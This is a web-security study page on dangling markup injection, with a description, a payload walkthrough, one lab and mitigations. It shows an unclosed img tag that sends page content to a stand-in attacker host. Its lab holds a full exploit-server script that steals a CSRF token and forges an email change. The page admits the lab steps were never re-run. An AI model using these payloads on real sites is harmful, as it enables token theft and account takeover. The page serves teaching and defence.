[Home](../README.md) / [Web security](README.md) / Browser attacks

# Dangling markup injection

| Reference | Details |
|---|---|
| **Summary** | An unclosed HTML element captures page content and sends it to an external server. |
| **Impact** | Disclosure of CSRF tokens and other page content. |
| **Typical severity** | Medium |
| **CWE** | [CWE-80](https://cwe.mitre.org/data/definitions/80.html), [CWE-116](https://cwe.mitre.org/data/definitions/116.html) |
| **OWASP Top 10 (2025)** | A05 Injection |
| **Where to test** | HTML injection points where scripts are blocked by filters or CSP |
| **Tools** | Burp Suite, exploit server |
| **Remediation** | Encode output, in particular `<`, `>` and quotes. |
| **Practice** | 1 step-by-step lab |

**On this page:** [Description](#description) · [Impact](#impact) · [How it works](#how-it-works) · [Labs](#labs) · [Mitigation](#mitigation)

## Description

This technique captures data from a page when full XSS is not possible, for example because of filters or CSP.

## Impact

- Theft of CSRF tokens, which allows actions as the victim.
- Disclosure of private page content, such as emails or financial data.
- It can work even where scripts are blocked.

## How it works

1. The app does not filter `>` or `"`, so an attacker can leave the attribute with `">`.
2. The attacker adds an image tag and does not close its address:

```html
"><img src='//attacker-website.com?
```

3. The browser keeps reading until the next single quote.
4. Everything in between becomes part of the URL and is sent to the attacker.

The captured text may include CSRF tokens, emails or financial data.

## Labs

Select a lab to open its steps.

<details>
<summary><b>Lab 1: Very strict CSP</b></summary>

**Goal:** Change the victim's email address although no outside scripts or images are allowed.

**Method:** An injected button changes the destination of the existing form. When the victim selects it, the CSRF token is sent to the exploit server and used in a second request.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Log in and see that the `email` value in the URL appears in the form. Closing the quote works.
2. Notice that the CSP does not limit where forms are sent, because `form-action` is missing.
3. Put this on the exploit server:

```html
<body>
<script>
const lab = "https://YOUR-LAB-ID.web-security-academy.net/";
const server = "https://YOUR-EXPLOIT-SERVER.exploit-server.net/exploit";
const csrf = new URL(location).searchParams.get('csrf');

if (csrf) {
  const form = document.createElement('form');
  form.method = 'POST';
  form.action = lab + 'my-account/change-email';
  for (const [name, value] of [['email', 'hacker@evil-user.net'], ['csrf', csrf]]) {
    const field = document.createElement('input');
    field.name = name;
    field.value = value;
    form.append(field);
  }
  document.body.append(form);
  form.submit();
} else {
  location = lab + `my-account?email=blah@blah%22%3E%3Cbutton+class=button%20formaction=${server}%20formmethod=get%20type=submit%3EClick%20me%3C/button%3E`;
}
</script>
</body>
```

4. Deliver it. The victim clicks **Click me**, the token arrives, and the page changes the email address.

Further reading: PortSwigger's [research on evading CSP](https://portswigger.net/research/evading-csp-with-dom-based-dangling-markup).

</details>

## Mitigation

- Encode output, especially `<`, `>` and quotes.
- Limit images, links and forms in the CSP with `img-src`, `base-uri` and `form-action`.
- Keep secrets out of pages that display user input.

---

Previous: [Content Security Policy (CSP)](21-content-security-policy.md) | Next: [Cross-site request forgery (CSRF)](23-csrf.md)
